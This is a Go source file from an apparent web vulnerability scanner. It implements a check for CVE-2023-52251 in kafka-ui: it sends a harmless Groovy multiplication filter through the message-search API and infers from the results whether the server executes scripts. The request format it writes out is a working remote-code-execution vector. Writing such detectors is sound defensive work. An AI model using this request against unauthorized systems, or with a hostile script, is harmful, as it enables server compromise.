package apps

import (
	"context"
	"encoding/json"
	"fmt"
	"math/rand/v2"
	"net/http"
	"net/url"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(KafkaUI{}) }

const ruleKafkaUIGroovy = "app.kafka-ui.cve-2023-52251"

// maxKafkaUITopics bounds the topics searched.
const maxKafkaUITopics = 3

// KafkaUI checks Provectus kafka-ui for CVE-2023-52251 (before 0.7.2): its
// message search takes a Groovy script as the filter and runs it, for
// anyone (kafka-ui has no authentication unless configured), so anyone
// runs code on the server.
//
// Where /api/clusters lists a cluster, it searches a topic's messages
// with the Groovy filter a*b == product, of numbers of its own, and again
// with the product off by one: the topic's messages returned for the true
// expression and none for the false one mean the server computed it. It
// needs a topic with a message; it tries a few. GET requests only; the
// script only multiplies. 0.7.2 runs no Groovy filters by default.
type KafkaUI struct{}

func (KafkaUI) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.kafka-ui",
		Name: "kafka-ui Groovy message filter (CVE-2023-52251)",
		Description: "On kafka-ui, searches a topic's messages with the Groovy filter a*b == product and with the " +
			"product off by one: messages for one and none for the other mean anyone runs code on the server. GET " +
			"requests only.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "kafka", "java", "rce"},
		Rules:         []string{ruleKafkaUIGroovy},
	}
}

func (KafkaUI) Run(ctx context.Context, env *engine.Env) error {
	clusters, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/api/clusters"}).String())
	if err != nil || clusters.Response.StatusCode != http.StatusOK {
		return nil
	}
	var cs []struct {
		Name   string `json:"name"`
		Status string `json:"status"`
	}
	if json.Unmarshal(clusters.Body, &cs) != nil {
		return nil
	}
	for _, c := range cs {
		if c.Name == "" || c.Status != "online" {
			continue
		}
		topics, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/api/clusters/" + url.PathEscape(c.Name) + "/topics"}).String())
		if err != nil || topics.Response.StatusCode != http.StatusOK {
			continue
		}
		var ts struct {
			Topics []struct {
				Name     string `json:"name"`
				Internal bool   `json:"internal"`
				Size     int64  `json:"segmentSize"`
			} `json:"topics"`
		}
		if json.Unmarshal(topics.Body, &ts) != nil {
			continue
		}
		tried := 0
		for _, t := range ts.Topics {
			if t.Internal || t.Size == 0 || tried >= maxKafkaUITopics {
				continue
			}
			tried++
			if f := kafkaUIFilter(ctx, env, c.Name, t.Name); f != nil {
				env.Emit(*f)
				return nil
			}
		}
	}
	return nil
}

// kafkaUISearch searches topic's messages with a Groovy filter and returns
// the answer and how many messages it held.
func kafkaUISearch(ctx context.Context, env *engine.Env, cluster, topic, script string) (*httpx.Exchange, int) {
	q := url.Values{"q": {script}, "filterQueryType": {"GROOVY_SCRIPT"}, "attempt": {"1"}, "limit": {"20"}, "page": {"0"},
		"seekDirection": {"FORWARD"}, "keySerde": {"String"}, "valueSerde": {"String"}, "seekType": {"BEGINNING"}}
	u := env.Target.ResolveReference(&url.URL{Path: "/api/clusters/" + url.PathEscape(cluster) + "/topics/" + url.PathEscape(topic) + "/messages",
		RawQuery: q.Encode()}).String()
	ex, err := env.HTTP.Get(ctx, u)
	if err != nil || ex.Response.StatusCode != http.StatusOK {
		return nil, 0
	}
	return ex, strings.Count(string(ex.Body), `"type":"MESSAGE"`)
}

func kafkaUIFilter(ctx context.Context, env *engine.Env, cluster, topic string) *finding.Finding {
	a, b := 1000+rand.IntN(9000), 1000+rand.IntN(9000) //nolint:gosec // not a secret
	yes := fmt.Sprintf("%d * %d == %d", a, b, a*b)
	no := fmt.Sprintf("%d * %d == %d", a, b, a*b+1)
	hit, n := kafkaUISearch(ctx, env, cluster, topic, yes)
	if hit == nil || n == 0 {
		return nil
	}
	miss, m := kafkaUISearch(ctx, env, cluster, topic, no)
	if miss == nil || m != 0 {
		return nil
	}
	ev := hit.Evidence()
	ev.Payload = yes
	ev.Related = append(ev.Related, miss.Exchange("The filter "+no+": no messages"))
	ev.Data = map[string]string{"cluster": cluster, "topic": topic,
		"shown": fmt.Sprintf("the Groovy filter %q returned %d of the topic's messages and %q none: the server computed it", yes, n, no)}
	return &finding.Finding{RuleID: ruleKafkaUIGroovy, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: hit.Request.URL.String(), Method: http.MethodGet, Parameter: "q", ParameterIn: "query"},
		Evidence: ev}
}
